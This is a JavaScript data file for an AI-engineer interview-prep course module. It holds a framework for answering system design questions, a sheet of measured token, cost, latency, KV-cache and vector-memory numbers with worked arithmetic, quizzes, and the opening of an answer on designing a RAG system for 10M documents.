window.MODULES = window.MODULES || [];
window.MODULES.push({
  id: "iq-1",
  track: "iq",
  num: "Real Q · 1",
  title: "The 25 AI engineer problems",
  time: "1–2 weeks",
  lede: `A widely shared LinkedIn list of 25 problems to rehearse before an AI engineer interview. Each answer opens with what you would say in the first 30 seconds, then thinks aloud like a senior engineer, using numbers measured in the AI track (Modules 1–9) or derived here with the arithmetic shown. Eight answers include code we ran with tests. Eleven more questions that 2025–2026 question banks ask often (text-to-SQL, speculative decoding, choosing a serving engine, a 30-million-claim batch job, agentic RAG, a code-execution sandbox, too many tools, A/B testing an LLM change, a voice agent’s latency budget, a 100 ms latency demand, a multi-tenant chatbot platform) follow the 25, each pointing to the lesson that measured the answer.`,
  tools: ["Answer framework: clarify → estimate → baseline → evaluate → deepen → operate", "Back-of-envelope token, latency and memory arithmetic", "Semantic cache with hit-rate and false-hit tracking", "Cheap/large model router with escalation", "No-progress loop detector", "JSON validate-and-repair loop", "PII detection with Luhn and Verhoeff checks", "SSE streaming with cancel and resume", "Prompt registry with canary and rollback", "LoRA fine-tune (PEFT)", "all-MiniLM-L6-v2", "Qwen2.5-0.5B-Instruct"],
  why: `<p>The AI track taught each topic once and measured it: tokens, retrieval, evals, agents, serving, security, fine-tuning. Interviews mix them. "Design a RAG system for 10M documents" needs chunking from Module 4, vector memory arithmetic from Module 3, evals from Module 5 and rollout from Module 7, in one 45-minute answer, said out loud.</p>
<p>This module is that practice. It teaches nothing new. Each of the 25 answers gives the direct answer first, then the reasoning, with numbers you can defend because the course measured them: a superseded refund policy that made the bot say "7 days" instead of 14, a judge model with kappa 0, a looping agent that burned 6,080 tokens, a semantic cache whose highest-scoring match was a wrong answer. Interviewers remember a candidate who says "I measured this" and can show the arithmetic.</p>
<p>For your goal (AI engineer, AI platform, AI security and forward-deployed roles), the strongest signal is judgement: what you would build first, how you would know it works, and what would break at scale. The two lessons give you a structure for any design question and a sheet of numbers to estimate with. The questions are the rehearsal.</p>`,
  lessons: [
    {
      t: "A framework for any AI system design answer",
      zero: `<p>The AI track (Modules 1–9) measured every part of an AI system on real runs. This module turns those measurements into interview answers. Here is the opening of a strong answer to "Design a chat assistant for a club with a million registered fans" (the design worked in AI Module 7, lesson 11), as you would say it out loud:</p>
<div class="worked"><b>The first 45 seconds</b><br>"Before I draw anything, a few questions: is this a general assistant or a support bot over our own data, which languages, and is there a latency target? I'll assume a support bot. Say 10% of the million fans are active daily and send 5 messages each: 500,000 messages a day, and about 21 requests a second in a busy hour. A real request I measured was 429 input tokens and 29 output, so the peak is about 536,000 input tokens a minute. That, not the request rate, is what hits provider limits. At an illustrative $3 / $15 per million tokens it costs about $861 a day before caching, and 75% of that is input. So prompt size, caching and routing are my first design levers."</div>
<p>In 45 seconds the candidate asked what the system is for, estimated with real numbers, found the binding constraint (tokens per minute and input cost), and chose what to design around. Nothing has been drawn yet, and the interviewer already trusts the rest of the answer.</p>
<p>That is the whole framework: <b>clarify → estimate → baseline → evaluate → deepen → operate → close with trade-offs</b>. A design answer is a sequence of decisions, and each decision is justified by a number or by a failure you have seen. The rest of this lesson walks through the seven moves on one question.</p>`,
      fig: { svg: `<svg viewBox="0 0 720 470" role="img" aria-label="The seven moves of a system design answer, each with its time budget and the real number that justifies it, for 'Design a RAG system for 10M documents'"><g data-s="1"><rect class="n-ai" x="16" y="8" width="688" height="64" rx="10"/><text class="t-b" x="28" y="28">The first 45 seconds (chat assistant for a million fans)</text><text class="t-s" x="28" y="46">10% active × 5 messages = 500,000 messages a day · about 21 requests a second at peak</text><text class="t-s" x="28" y="62">429 in + 29 out tokens → about 536,000 input tokens a minute · about $861 a day, 75% input</text></g><g data-s="2"><rect class="n" x="16" y="86" width="150" height="44" rx="10"/><text class="t-l" x="28" y="114">1  Clarify</text><rect class="bar-ai" x="178" y="100" width="18" height="16" rx="3"/><text class="t-n" x="202" y="113">3 min</text><text class="t-b" x="338" y="104">Users, permissions, freshness, cost of a wrong answer</text><text class="t-s" x="338" y="122">write the answers down as requirements</text></g><g data-s="3"><rect class="n" x="16" y="140" width="150" height="44" rx="10"/><text class="t-l" x="28" y="168">2  Estimate</text><rect class="bar-ai" x="178" y="154" width="24" height="16" rx="3"/><text class="t-n" x="208" y="167">4 min</text><text class="t-b" x="338" y="158">10M docs ≈ 13.2B tokens ≈ 50M chunks ≈ 77 GB of vectors</text><text class="t-s" x="338" y="176">exact search about 3.7 s per query → approximate index</text></g><g data-s="4"><rect class="n" x="16" y="194" width="150" height="44" rx="10"/><text class="t-l" x="28" y="222">3  Baseline</text><rect class="bar-ai" x="178" y="208" width="42" height="16" rx="3"/><text class="t-n" x="226" y="221">7 min</text><text class="t-b" x="338" y="212">load → chunk → hybrid search → rerank → answer</text><text class="t-s" x="338" y="230">with citations, or “I don't know”</text></g><g data-s="5"><rect class="n" x="16" y="248" width="150" height="44" rx="10"/><text class="t-l" x="28" y="276">4  Evaluate</text><rect class="bar-ai" x="178" y="262" width="30" height="16" rx="3"/><text class="t-n" x="214" y="275">5 min</text><text class="t-b" x="338" y="266">golden set, recall@k, a gate in CI</text><text class="t-s" x="338" y="284">Module 5's gate caught a prompt revert: 24/30 → 19/30</text></g><g data-s="6"><rect class="n-ai" x="16" y="302" width="150" height="44" rx="10"/><text class="t-l" x="28" y="330">5  Deepen</text><rect class="bar-ai" x="178" y="316" width="90" height="16" rx="3"/><text class="t-n" x="274" y="329">15 min</text><text class="t-b" x="338" y="320">the riskiest part: freshness and permissions</text><text class="t-s" x="338" y="338">no status filter: “7 days” instead of 14</text></g><g data-s="7"><rect class="n" x="16" y="356" width="150" height="44" rx="10"/><text class="t-l" x="28" y="384">6  Operate</text><rect class="bar-ai" x="178" y="370" width="30" height="16" rx="3"/><text class="t-n" x="214" y="383">5 min</text><text class="t-b" x="338" y="374">trace per stage, cost per request, 95th percentile</text><text class="t-s" x="338" y="392">a canary for every change</text></g><g data-s="8"><rect class="n-ok" x="16" y="410" width="150" height="44" rx="10"/><text class="t-l" x="28" y="438">7  Close</text><rect class="bar-ai" x="178" y="424" width="18" height="16" rx="3"/><text class="t-n" x="202" y="437">3 min</text><text class="t-b" x="338" y="428">two trade-offs and what you would build next</text><text class="t-s" x="338" y="446">int8 vectors 19 GB vs float32 77 GB</text></g></svg>`, steps: ["A strong answer starts with numbers, not boxes. In 45 seconds: 500,000 messages a day, about 21 requests a second at peak, 429 input and 29 output tokens per request, so about 536,000 input tokens a minute and about $861 a day at illustrative prices, 75% of it input. The binding constraint is tokens and input cost.", "The framework, on question 1, “Design a RAG system for 10M documents”. Move 1, clarify (about 3 minutes): ask only questions whose answers change the design, and write them on the board as requirements.", "Move 2, estimate (about 4 minutes): 10M documents of 1,000 words at 1.32 tokens per word is about 13.2 billion tokens, 50M chunks, about 77 GB of 384-number vectors. Exact search would take about 3.7 s per query, so you need an approximate index.", "Move 3, baseline (about 7 minutes): the simplest system that works end to end, from loading and chunking to hybrid search, reranking and an answer with citations or “I don't know”.", "Move 4, evaluate (about 5 minutes): say how you will know it works before optimising: a golden set, recall@k, answer correctness, and a gate in CI. Module 5's gate caught a prompt revert, 24/30 → 19/30.", "Move 5, deepen (about 15 minutes, the longest): go deep on the riskiest part. Here, freshness and permissions: without a status filter the superseded refund policy ranked first and the bot said “7 days” instead of 14.", "Move 6, operate (about 5 minutes): tracing per stage, cost per request, 95th-percentile latency, a canary for every change, and what you alert on.", "Move 7, close (about 3 minutes): two trade-offs, for example int8 vectors at 19 GB against float32 at 77 GB, and what you would build next. The minutes add up to 42: a suggested split for a 45-minute round, leaving about 3 for the interviewer's questions. Not a rule."], cap: "Clarify → estimate → baseline → evaluate → deepen → operate → close: each move's suggested minutes and the measured number that justifies it." },
      how: `<p>Take question 1, "Design a RAG system for 10M documents". RAG (retrieval-augmented generation) means finding the relevant passages in your documents and giving them to the model with the question (AI Module 4, lesson 1). Here is each move, with what you say.</p>
<p><b>1. Clarify (about 3 minutes).</b> Ask only questions whose answers change the design. Who asks, and must they see only documents they are allowed to see? How fresh must answers be? What does a wrong answer cost (a refund amount versus a match report)? Is there a latency target? Write the answers on the board as requirements.</p>
<p><b>2. Estimate (about 4 minutes).</b> Turn requirements into sizes. With 1,000 words per document (an assumption you state) and 1.32 tokens per word (measured in Module 1, lesson 2), 10M documents are about 13.2 billion tokens, or 50M chunks of about 300 tokens. At 384 numbers per vector in float32 that is about 77 GB of vectors. Exact search took 74 ms per million vectors in Module 4, lesson 7, so 50M would take about 3.7 s per query: you need an approximate index. Lesson 2 shows each line of this arithmetic.</p>
<p><b>3. Baseline (about 7 minutes).</b> Draw the simplest system that works end to end: load and chunk, hybrid search, rerank, answer with citations or "I don't know". Say why each box exists in one sentence.</p>
<p><b>4. Evaluate (about 5 minutes).</b> Say how you will know it works before you optimise anything: a golden set of real questions labelled with their answer chunk, recall@k for retrieval, correctness and faithfulness for answers, and a gate in CI (Module 5).</p>
<p><b>5. Deepen (about 15 minutes).</b> Pick the part with the most risk for this use case and go deep: here, freshness and permissions. Quote the failure: without a status filter, the superseded 2024 refund policy ranked first and the bot said "7 days" instead of 14 (Module 4, lesson 11).</p>
<p><b>6. Operate (about 5 minutes).</b> Tracing per stage, cost per request, 95th-percentile latency, a canary for changes, and what you alert on (Modules 5 and 7).</p>
<p><b>7. Close (about 3 minutes).</b> Name two trade-offs you made and what you would build next, and why. The minute counts add up to 42: a suggested split for a 45-minute round that leaves about 3 minutes for the interviewer's own questions, not a rule; follow the interviewer when they steer.</p>`,
      flow: {
        title: "Question 1 in 45 minutes: the seven moves",
        steps: [
          { t: "Clarify", d: "Users, document types, freshness, permissions, cost of a wrong answer, latency target. Write them down as requirements; each one will justify a box later." },
          { t: "Estimate", d: "10M docs × 1,324 tokens ≈ 13.2B tokens ≈ 50M chunks of 300 tokens → about 77 GB of 384-d float32 vectors; exact search would take about 3.7 s per query, so an approximate index is required." },
          { t: "Baseline", d: "Load → structure-aware chunks → hybrid search (BM25 keyword search + vector search, merged by Reciprocal Rank Fusion) → rerank to the top 5 → answer with citations or abstain." },
          { t: "Evaluate", d: "Golden set labelled with gold chunks; recall@k (the share of questions whose gold chunk is in the top k) at the k you send; answer correctness; a CI gate with a baseline and a tolerance. Module 5's gate caught a prompt revert: 24/30 → 19/30." },
          { t: "Deepen", d: "Spend the most time on the riskiest part: metadata filters for status and audience, because similarity cannot tell a current policy from a superseded one (the 7-vs-14-days failure)." },
          { t: "Operate", d: "A trace with a span per stage, cost per request, 95th-percentile time to first token, freshness of the newest indexed document, a canary for every change." },
          { t: "Close", d: "Two trade-offs (for example: reranker quality vs about 0.4 s of CPU latency; int8 vectors at 19 GB vs float32 at 77 GB) and the next thing you would build, justified by what you would measure." }
        ]
      },
      deep: `<p>Senior interviewers are not checking whether you know the boxes. Most candidates draw the same RAG diagram. They probe three things.</p>
<p><b>Do your decisions come from numbers?</b> "We need an approximate index" is a guess. "Exact search was 74 ms per million vectors, so 50M is about 3.7 s per query, which misses a 1-second target" is a decision. Lesson 2 gives you a sheet of such numbers.</p>
<p><b>Do you know how it fails?</b> For every box, have one real failure ready. The course gives you plenty, each measured: a fixed-size chunk that cut "refund ticket holders within 14 days" in half (Module 4, lesson 4); dense search confidently returning the 2026 season ticket for a 2025 product code (lesson 6); a 0.5B judge that said PASS to all 20 answers (Module 5, lesson 5); an agent that invented a new refund id on every call so an exact-repeat detector never fired (Module 6, lesson 5).</p>
<p><b>Can you weigh both sides?</b> Every choice costs something. A reranker improved recall@1 from 0.907 to 0.981 but added latency and hurt one query. A semantic cache saves calls but served wrong answers at every threshold we tried. Saying the cost of your own choice is the clearest seniority signal.</p>
<p>When you meet a question you have never seen, map it to a known shape first. Almost every AI design question is one of five:</p>
<div class="tbl"><table><thead><tr><th>Shape</th><th>Example questions here</th><th>Where it is taught</th><th>A measured fact to quote</th></tr></thead><tbody>
<tr><td>Retrieval over your data</td><td>1, 2, 3, 4, 5, 14</td><td>Module 4</td><td>No status filter → "7 days" instead of 14</td></tr>
<tr><td>Calling models cheaply and fast</td><td>6, 7, 8, 9, 25</td><td>Modules 2 and 7</td><td>TTFT 341 ms at 43 prompt tokens, 15,479 ms at 1,768</td></tr>
<tr><td>Agents that act</td><td>10, 11, 12, 17, 23</td><td>Modules 6 and 8</td><td>Naive agent 3/6 tasks, 1 wrong refund; guarded 5/6, none</td></tr>
<tr><td>Knowing it works</td><td>13, 15, 16, 24</td><td>Module 5</td><td>CI gate: 24/30 → 19/30 on a prompt revert</td></tr>
<tr><td>Changing or running the model</td><td>19, 20, 21</td><td>Modules 3, 7 and 9</td><td>Batch 16: 73.1 vs 9.1 tokens/s</td></tr>
</tbody></table></div>
<p>If you do not know something, say what you would measure to find out. "I haven't run vLLM at this size; I'd load-test with our real prompt lengths and read the 95th-percentile time to first token" is a strong answer. Inventing a number is a weak one.</p>`,
      prod: `<p>Practise the framework the way you would practise a talk.</p>
<ul><li><b>Time yourself.</b> Answer one question from this module per day, out loud, with a 45-minute timer and a blank page. Recording it shows where you ramble.</li>
<li><b>Keep a one-page number sheet</b> (lesson 2) and know each number's source. If an interviewer asks "where does 1.32 tokens per word come from?", you can say "a 37-word report was 49 GPT-4o tokens".</li>
<li><b>State assumptions as assumptions.</b> "10% daily active is my assumption; I'd check it against our analytics." Interviewers are fine with assumptions. They are not fine with hidden ones.</li>
<li><b>Pitfall: diving into one box.</b> Ten minutes on vector-index tuning before the system works end to end is the most common way to run out of time. Baseline first, then deepen.</li>
<li><b>Pitfall: no evaluation.</b> A design with no way to know it works reads as a demo, not a system.</li></ul>
<div class="say"><b>Say it in an interview:</b> "Let me clarify the use case and the constraints first, then estimate the load and cost, then sketch the simplest end-to-end version, say how we'd measure it, and spend most of the time on the part with the most risk here, which I think is permissions and freshness. I'll finish with the trade-offs I made."</div>
<p>Next: the estimate step needs numbers you can defend. The next lesson collects them, each from a course measurement or from arithmetic you can redo on a whiteboard.</p>`,
      quiz: [
        { q: "The interviewer says: \"Design a RAG system for 10M documents.\" What should you do first?", o: ["Start drawing the vector database, since that is the hardest part at 10M documents", "Ask a few questions whose answers change the design (users, permissions, freshness, cost of a wrong answer, latency), then estimate sizes", "Choose the LLM, because everything else depends on it", "Explain why fine-tuning would be better than RAG"], a: 1, why: "Requirements decide the design: permissions add filters, freshness adds incremental indexing, a latency target decides whether you can afford a reranker. Drawing first means redrawing later. Choosing a model is one later decision among many, and arguing against the question wastes the round." },
        { q: "In the million-fan chat estimate, which number tells you whether you will hit a provider's rate limit at peak?", o: ["About 21 requests per second", "About 536,250 input tokens per minute", "1,000,000 registered users", "About $861 per day"], a: 1, why: "Provider limits are set in tokens per minute as well as requests per minute, and with 429-token prompts the token limit binds first. 21 requests per second sounds small; 536,250 tokens a minute is what you must fit inside the quota or your own GPU capacity." },
        { q: "Five minutes remain and you have not discussed evaluation. What is the best use of them?", o: ["Add more boxes (a message queue and a second region) so the design looks complete", "Say how you would measure it (golden set with gold chunks, recall@k, correctness, a CI gate) and name the next risk you would test", "Apologise and ask for more time", "Go deeper on the embedding model's architecture"], a: 1, why: "Evaluation is what turns a diagram into a system you can ship and improve. Two minutes on how you would know it works, plus one named risk, is worth more than extra boxes. More depth on embeddings answers a question nobody asked." }
      ]
    },
    {
      t: "Back-of-envelope numbers every AI engineer should know",
      zero: `<p>In the last lesson the estimate step decided the design. Here are the numbers this course actually measured, each from a real run, that you can estimate with:</p>
<div class="tbl"><table><thead><tr><th>Quantity</th><th>Measured value</th><th>Where</th></tr></thead><tbody>
<tr><td>Tokens per English word</td><td>a 37-word report = 49 GPT-4o tokens, so about <b>1.32</b> (about 755 words per 1,000 tokens)</td><td>Module 1, lesson 2</td></tr>
<tr><td>One RAG chat request</td><td><b>429</b> input + <b>29</b> output tokens; 75% of the cost is input</td><td>Module 7, lesson 3</td></tr>
<tr><td>Time to first token (TTFT)</td><td><b>341 ms</b> at 43 prompt tokens, <b>3,947 ms</b> at 392, <b>15,479 ms</b> at 1,768</td><td>Module 7, lesson 5</td></tr>
<tr><td>Decode speed (output tokens per second once the answer has started), one request</td><td><b>6.7–8.3</b> tokens per second</td><td>Module 7, lesson 5</td></tr>
<tr><td>Batching 16 requests</td><td><b>73.1</b> tokens/s in total vs <b>9.1</b> for one (8.0×)</td><td>Module 7, lesson 6</td></tr>
<tr><td>KV cache per token</td><td><b>12,288 bytes</b> (Qwen2.5-0.5B, 16-bit); 73,728 (GPT-2, 32-bit)</td><td>Module 3, lesson 8</td></tr>
<tr><td>Vectors in memory</td><td>1M × 384 float32 = <b>1.54 GB</b>; exact search <b>74 ms</b> per query</td><td>Module 4, lesson 7</td></tr>
<tr><td>Embedding speed</td><td>about <b>105 chunks/s</b> with MiniLM on one CPU</td><td>Module 4, lesson 16</td></tr>
</tbody></table></div>
<p>Every timing comes from a 0.5B-parameter model or a small embedding model on a shared laptop CPU. A hosted model on GPUs is many times faster, so never quote these as production speeds. Use them for two things: the <b>shape</b> (what grows with what), and <b>arithmetic</b> (bytes, tokens and dollars, which do not depend on the hardware).</p>
<p>A back-of-envelope estimate is a calculation you can do on a whiteboard in a minute, accurate to within a factor of two or so, that tells you which constraint binds: memory, latency, rate limits or money.</p>`,
      fig: { svg: `<svg viewBox="0 0 720 480" role="img" aria-label="Back-of-envelope arithmetic on one measured request: tokens, the parts of the prompt, cost, latency, GPU memory and vector memory"><g data-s="1"><rect class="n-ai" x="16" y="8" width="688" height="40" rx="10"/><text class="t-b" x="28" y="26">1  Text → tokens: a 37-word report = 49 GPT-4o tokens</text><text class="t-n" x="28" y="42">tokens ≈ words × 1.32</text><text class="t-s" x="692" y="42" text-anchor="end">Hindi: about 1.5× the tokens</text></g><g data-s="2"><text class="t-b" x="16" y="72">One real request, 429 input tokens (Qwen tokenizer, Module 7, lesson 3)</text><text class="t-s" x="220" y="99" text-anchor="end">system rules</text><rect class="bar-m" x="230" y="86" width="216" height="16" rx="2"/><text class="t-s" x="452" y="99">135 tok · $0.000405</text><text class="t-s" x="220" y="123" text-anchor="end">retrieved context (3 chunks)</text><rect class="bar-ai" x="230" y="110" width="337.6" height="16" rx="2"/><text class="t-s" x="573.6" y="123">211 tok · $0.000633</text><text class="t-s" x="220" y="147" text-anchor="end">chat history (2 turns)</text><rect class="bar-m" x="230" y="134" width="57.6" height="16" rx="2"/><text class="t-s" x="293.6" y="147">36 tok · $0.000108</text><text class="t-s" x="220" y="171" text-anchor="end">user question</text><rect class="bar-m" x="230" y="158" width="35.2" height="16" rx="2"/><text class="t-s" x="271.2" y="171">22 tok · $0.000066</text><text class="t-s" x="220" y="195" text-anchor="end">chat-template markers</text><rect class="bar-m" x="230" y="182" width="40" height="16" rx="2"/><text class="t-s" x="276" y="195">25 tok · $0.000075</text></g><g data-s="3"><text class="t-s" x="220" y="219" text-anchor="end">answer (output)</text><rect class="bar-warn" x="230" y="206" width="46.4" height="16" rx="2"/><text class="t-s" x="282.4" y="219">29 tok · $0.000435</text></g><g data-s="4"><rect class="n-ai" x="16" y="240" width="336" height="104" rx="10"/><text class="t-b" x="28" y="260">2  Cost per request ($3 in / $15 out per 1M)</text><text class="t-m" x="28" y="282">429 × $3 / 1,000,000 = $0.001287</text><text class="t-m" x="28" y="301">29 × $15 / 1,000,000 = $0.000435</text><text class="t-n" x="28" y="320">$0.001722 per request · 75% of it input</text></g><g data-s="5"><rect class="n" x="368" y="240" width="336" height="104" rx="10"/><text class="t-b" x="380" y="260">3  Latency = TTFT + (output − 1) ÷ speed</text><text class="t-m" x="380" y="282">0.431 + 89 ÷ 2.56 ≈ 35.2 s</text><text class="t-s" x="380" y="301">measured: 35.2 s (Module 2, lesson 4)</text><text class="t-s" x="380" y="320">each extra prompt token: about 8.8 ms</text></g><g data-s="6"><rect class="n" x="16" y="358" width="336" height="104" rx="10"/><text class="t-b" x="28" y="378">4  GPU memory, 8B model, 80 GB GPU</text><text class="t-m" x="28" y="400">weights: 8B × 2 bytes = 16 GB</text><text class="t-m" x="28" y="419">KV: 2 × 32 × 8 × 128 × 2 = 128 KiB/token</text><text class="t-s" x="28" y="438">8,192 tokens = 1.0 GiB → about 52 sequences</text></g><g data-s="7"><rect class="n" x="368" y="358" width="336" height="104" rx="10"/><text class="t-b" x="380" y="378">5  Vectors = count × dimensions × bytes</text><text class="t-m" x="380" y="400">1M × 384 × 4 bytes = 1.54 GB</text><text class="t-s" x="380" y="419">50M chunks: about 77 GB in float32</text><text class="t-s" x="380" y="438">about 19 GB as 8-bit integers</text></g></svg>`, steps: ["Formula 1, text to tokens: a 37-word report was 49 GPT-4o tokens, about 1.32 tokens per English word. Hindi took about 1.5× the tokens of the same text, so budget per language.", "One real RAG chat request from Module 7, lesson 3: 429 input tokens. The retrieved context (3 chunks) is the biggest part at 211 tokens, then the system rules at 135.", "The answer is only 29 output tokens. Output costs 5× more per token at these prices, but the prompt is 15× longer.", "Formula 2, cost: 429 × $3 per million = $0.001287 for input, 29 × $15 per million = $0.000435 for output, $0.001722 per request at illustrative prices. 75% of it is input; at 100,000 requests a day for 30 days, about $5,166 a month.", "Formula 3, latency: time to first token plus the remaining output tokens divided by decode speed. 0.431 + 89 ÷ 2.56 ≈ 35.2 s, against 35.2 s measured. Each extra prompt token added about 8.8 ms to the first token on our CPU.", "Formula 4, GPU memory for an 8B model (Llama-3-8B's shape): weights 8B × 2 bytes = 16 GB; the KV cache is 128 KiB per token, so one 8,192-token sequence is 1.0 GiB, and an 80 GB GPU holds about 52 such sequences.", "Formula 5, vectors: 1M × 384 numbers × 4 bytes = 1.54 GB. For 50M chunks, about 77 GB in float32 or about 19 GB as 8-bit integers."], cap: "The five estimating formulas, each worked with a real measured input; the bars are the parts of one real 429 + 29 token request and their cost at illustrative prices." },
      how: `<p>Five formulas cover almost every estimate. Each is shown with real inputs.</p>
<p><b>1. Text to tokens.</b></p>
<div class="formula">tokens ≈ words × 1.32 (English, GPT-4o tokenizer)</div>
<p>A 1,000-word document ≈ 1,324 tokens. Hindi took about 1.5× the tokens of the same English text on GPT-4o (Module 1, lesson 2), so budget per language.</p>
<p><b>2. Cost per request and per month.</b></p>
<div class="formula">cost = input tokens × input price + output tokens × output price</div>
<div class="worked"><b>Worked example</b> (illustrative $3 / $15 per million tokens)<br>input: 429 × $3 / 1,000,000 = $0.001287<br>output: 29 × $15 / 1,000,000 = $0.000435<br>per request: $0.001722 → at 100,000 requests a day × 30 days ≈ $5,166 a month</div>
<p><b>3. Latency.</b></p>
<div class="formula">total time ≈ TTFT + (output tokens − 1) ÷ decode tokens per second</div>
<p>Module 2, lesson 4 measured TTFT 0.431 s and 2.56 tokens/s for a 90-token answer: 0.431 + 89 ÷ 2.56 ≈ 35.2 s, against 35.2 s measured. TTFT grows with prompt length: on our CPU each extra prompt token added about 8.8 ms ((15,479 − 341) ÷ (1,768 − 43)).</p>
<p><b>4. GPU memory for serving.</b></p>
<p>The KV cache stores the keys and values the model computed for every token so far, so each new token reuses them instead of recomputing the whole text (Module 3, lesson 8). It grows with every token of every active sequence.</p>
<div class="formula">memory ≈ weights + KV cache + overhead; weights = parameters × bytes per parameter; KV per token = 2 × layers × KV heads × head dim × bytes</div>
<div class="worked"><b>Worked example</b> (an 8B model with Llama-3-8B's published shape: 32 layers, 8 KV heads, head dim 128)<br>weights: 8B × 2 bytes = 16 GB at 16-bit, 4 GB at 4-bit<br>KV per token: 2 × 32 × 8 × 128 × 2 = 131,072 bytes = 128 KiB<br>one 8,192-token sequence: 131,072 × 8,192 = 1.0 GiB<br>80 GB GPU, keep 10% spare, minus 16 GB weights ≈ 56 GB → about 52 sequences of 8k, or 208 of 2k</div>
<p><b>5. Vectors.</b></p>
<div class="formula">vector memory = vectors × dimensions × bytes per number</div>
<p>1M × 384 × 4 bytes = 1.54 GB (Module 4, lesson 7). 50M chunks: about 77 GB in float32, about 19 GB as 8-bit integers, about 205 GB at 1,024 dimensions.</p>`,
      deep: `<p>The arithmetic is easy. The traps are in what you feed it.</p>
<p><b>CPU timings are not GPU timings.</b> Our 341 ms TTFT and 8 tokens/s came from a 0.5B model on a laptop CPU with a load average of 22. Use them for ratios ("TTFT fell 75% when the prompt went from 1,768 to 392 tokens"), never as absolute production numbers. For a hosted model, measure your own from the client.</p>
<p><b>Averages hide the tail.</b> Size for the 95th percentile (p95: the value 95% of requests stay under) of prompt length and output length, not the mean. In Module 7, lesson 5, going from 392 to 1,768 prompt tokens made TTFT about four times longer, so a few long prompts dominate the tail.</p>
<p><b>Prompts grow inside a conversation and an agent.</b> Each agent step resends the whole history. In Module 6, lesson 5 the looping agent's prompt grew by about 56 tokens a step, so 12 steps cost 6,080 input tokens in total; total input grows roughly with the square of the number of steps. Chat history behaves the same way until you summarise it.</p>
<p><b>Rate limits are in tokens, not only requests.</b> 21 requests per second sounds tiny. At 429 tokens each it is about 536,250 input tokens a minute at peak, and that is what you compare with a provider's tokens-per-minute quota.</p>
<p><b>Units.</b> 1 GiB = 2³⁰ bytes ≈ 1.074 GB. KV and GPU memory are usually quoted in GiB, disk and prices in GB. Mixing them is a 7% error, which rarely matters; mixing bits and bytes is an 8× error, which always does.</p>
<p><b>Throughput needs utilisation.</b> Batching gave 73.1 tokens/s on our CPU, which is about 3.8 hours of that machine per million output tokens. The self-host price per million tokens is the hourly machine cost × that number, but only if the machine is busy all day; quiet hours still cost money (Module 7, lesson 8).</p>
<p><b>Say the uncertainty.</b> "About 77 GB, assuming 1,000-word documents and 300-token chunks; if documents are ten times longer, it is ten times more" is better than a precise-sounding number.</p>`,
      prod: `<p>Use the calculator below to rehearse the cost estimate: put in the measured 429 input and 29 output tokens, a request volume, and prices from your provider's current pricing page, then try the levers (prompt caching, cache hit rate, routing to a small model). Question 6 stacks the same levers with the arithmetic shown.</p>
<ul><li><b>Write the estimate as a table on the board:</b> quantity, value, and whether it is measured, calculated or assumed. Module 7, lesson 11 does exactly this for a million users.</li>
<li><b>Re-measure on your own system</b> before you commit to hardware or a budget: token counts with the provider's tokenizer, TTFT and tokens per second from the client, at p95.</li>
<li><b>Date your prices.</b> Prices change often; an estimate without a date and source is stale on arrival.</li></ul>
<div class="say"><b>Say it in an interview:</b> "A request I measured was 429 input and 29 output tokens, so at $3 and $15 per million it's about 0.17 cents, three-quarters of it input. For memory: KV cache is 2 × layers × KV heads × head dim × bytes per token, about 128 KiB for an 8B model at 16-bit, so an 8k context is 1 GiB per sequence. Those two numbers usually tell me whether money, rate limits or GPU memory binds first."</div>
<p>Next: the 25 questions. Each one uses the framework from lesson 1 and the numbers from this lesson.</p>`,
      widget: "cost",
      quiz: [
        { q: "A RAG prompt is 1,768 tokens and time to first token is too high. Which change helps TTFT the most?", o: ["Cut the retrieved context so the prompt is about 400 tokens", "Ask for a shorter answer", "Lower the temperature", "Turn on streaming"], a: 0, why: "TTFT is mostly prefill, which grows with prompt length: in Module 7, lesson 5 it fell from 15,479 ms at 1,768 tokens to 3,947 ms at 392. A shorter answer cuts total time, not TTFT. Temperature does not change speed. Streaming shows the first token sooner than a blocking call would show anything, but it does not make the first token arrive earlier." },
        { q: "A model has 32 layers, 8 KV heads and head dimension 128, served at 16-bit. How much KV cache does one token need?", o: ["64 KiB", "128 KiB", "1 GiB", "32 KiB"], a: 1, why: "2 (keys and values) × 32 × 8 × 128 × 2 bytes = 131,072 bytes = 128 KiB. Forgetting the factor of 2 for keys and values gives 64 KiB. 1 GiB is for a whole 8,192-token sequence." },
        { q: "100,000 requests a day, 429 input and 29 output tokens each, at $3 / $15 per million tokens. About how much a month?", o: ["$172", "$1,722", "$5,166", "$51,660"], a: 2, why: "$0.001722 per request × 100,000 = $172.20 a day, × 30 = $5,166 a month. $172 is the daily figure; the other two are off by a factor of 10 in either direction, the usual slip when converting per-million prices." }
      ]
    }
  ],
  questions: [
    {
      q: "Design a RAG system for 10M documents",
      l: "system design",
      src: "LinkedIn · 25 AI engineer problems #1",
      a: `<h4>Short answer</h4>
<p>"I'd keep the standard two-stage design: hybrid search (keyword BM25 plus vector search) over structure-aware chunks, a reranker on the shortlist, and a model that answers only from the top few chunks with citations, or says it doesn't know. At 10M documents search speed is a solved problem with an approximate index. The hard parts are keeping about 50M chunks fresh and permission-correct, and proving answers are right, so metadata filters, incremental ingestion and an eval set come first."</p>
<h4>Full answer</h4>
<p><b>Clarify.</b> Who asks, and may every user see every document? How fresh must answers be (minutes for policies, days for archives)? What does a wrong answer cost? Is there a latency target, say p95 under 3 seconds to first token? I'll assume per-user permissions, policies that change weekly, and that target.</p>
<p><b>Estimate</b> (assumptions marked; the rest from course measurements):</p>
<div class="worked">document size: 1,000 words (assumed) × 1.32 tokens/word (Module 1, lesson 2) ≈ 1,324 tokens<br>corpus: 10M × 1,324 ≈ 13.2 billion tokens<br>chunks: 1,324 ÷ 300-token chunks (assumed) → 5 per document → 50M chunks<br>vectors: 50M × 384 numbers × 4 bytes ≈ 77 GB (float32); ≈ 19 GB as 8-bit integers; ≈ 205 GB with a 1,024-dimension model<br>embedding: 50M ÷ 105 chunks/s (MiniLM on one CPU, Module 4, lesson 16) ≈ 5.5 days; spread over 64 workers ≈ 2.1 hours if it scales linearly (an assumption to load-test)<br>exact search: 74 ms per 1M vectors (Module 4, lesson 7) × 50 ≈ 3.7 s per query, which misses the target, so use an approximate nearest-neighbour (ANN) index</div>
<p><b>Ingestion.</b> Parse each format properly (PDF layout, HTML, tables kept whole; Module 4, lesson 3), chunk along structure with the title and section path in each chunk, and give every chunk a stable id and metadata: source, owner, audience or group list, version status, dates. Hash each document so that only changed documents are re-chunked and re-embedded. Embedding workers read from a queue and write to the index; on a policy update, the same job marks the old version superseded.</p>
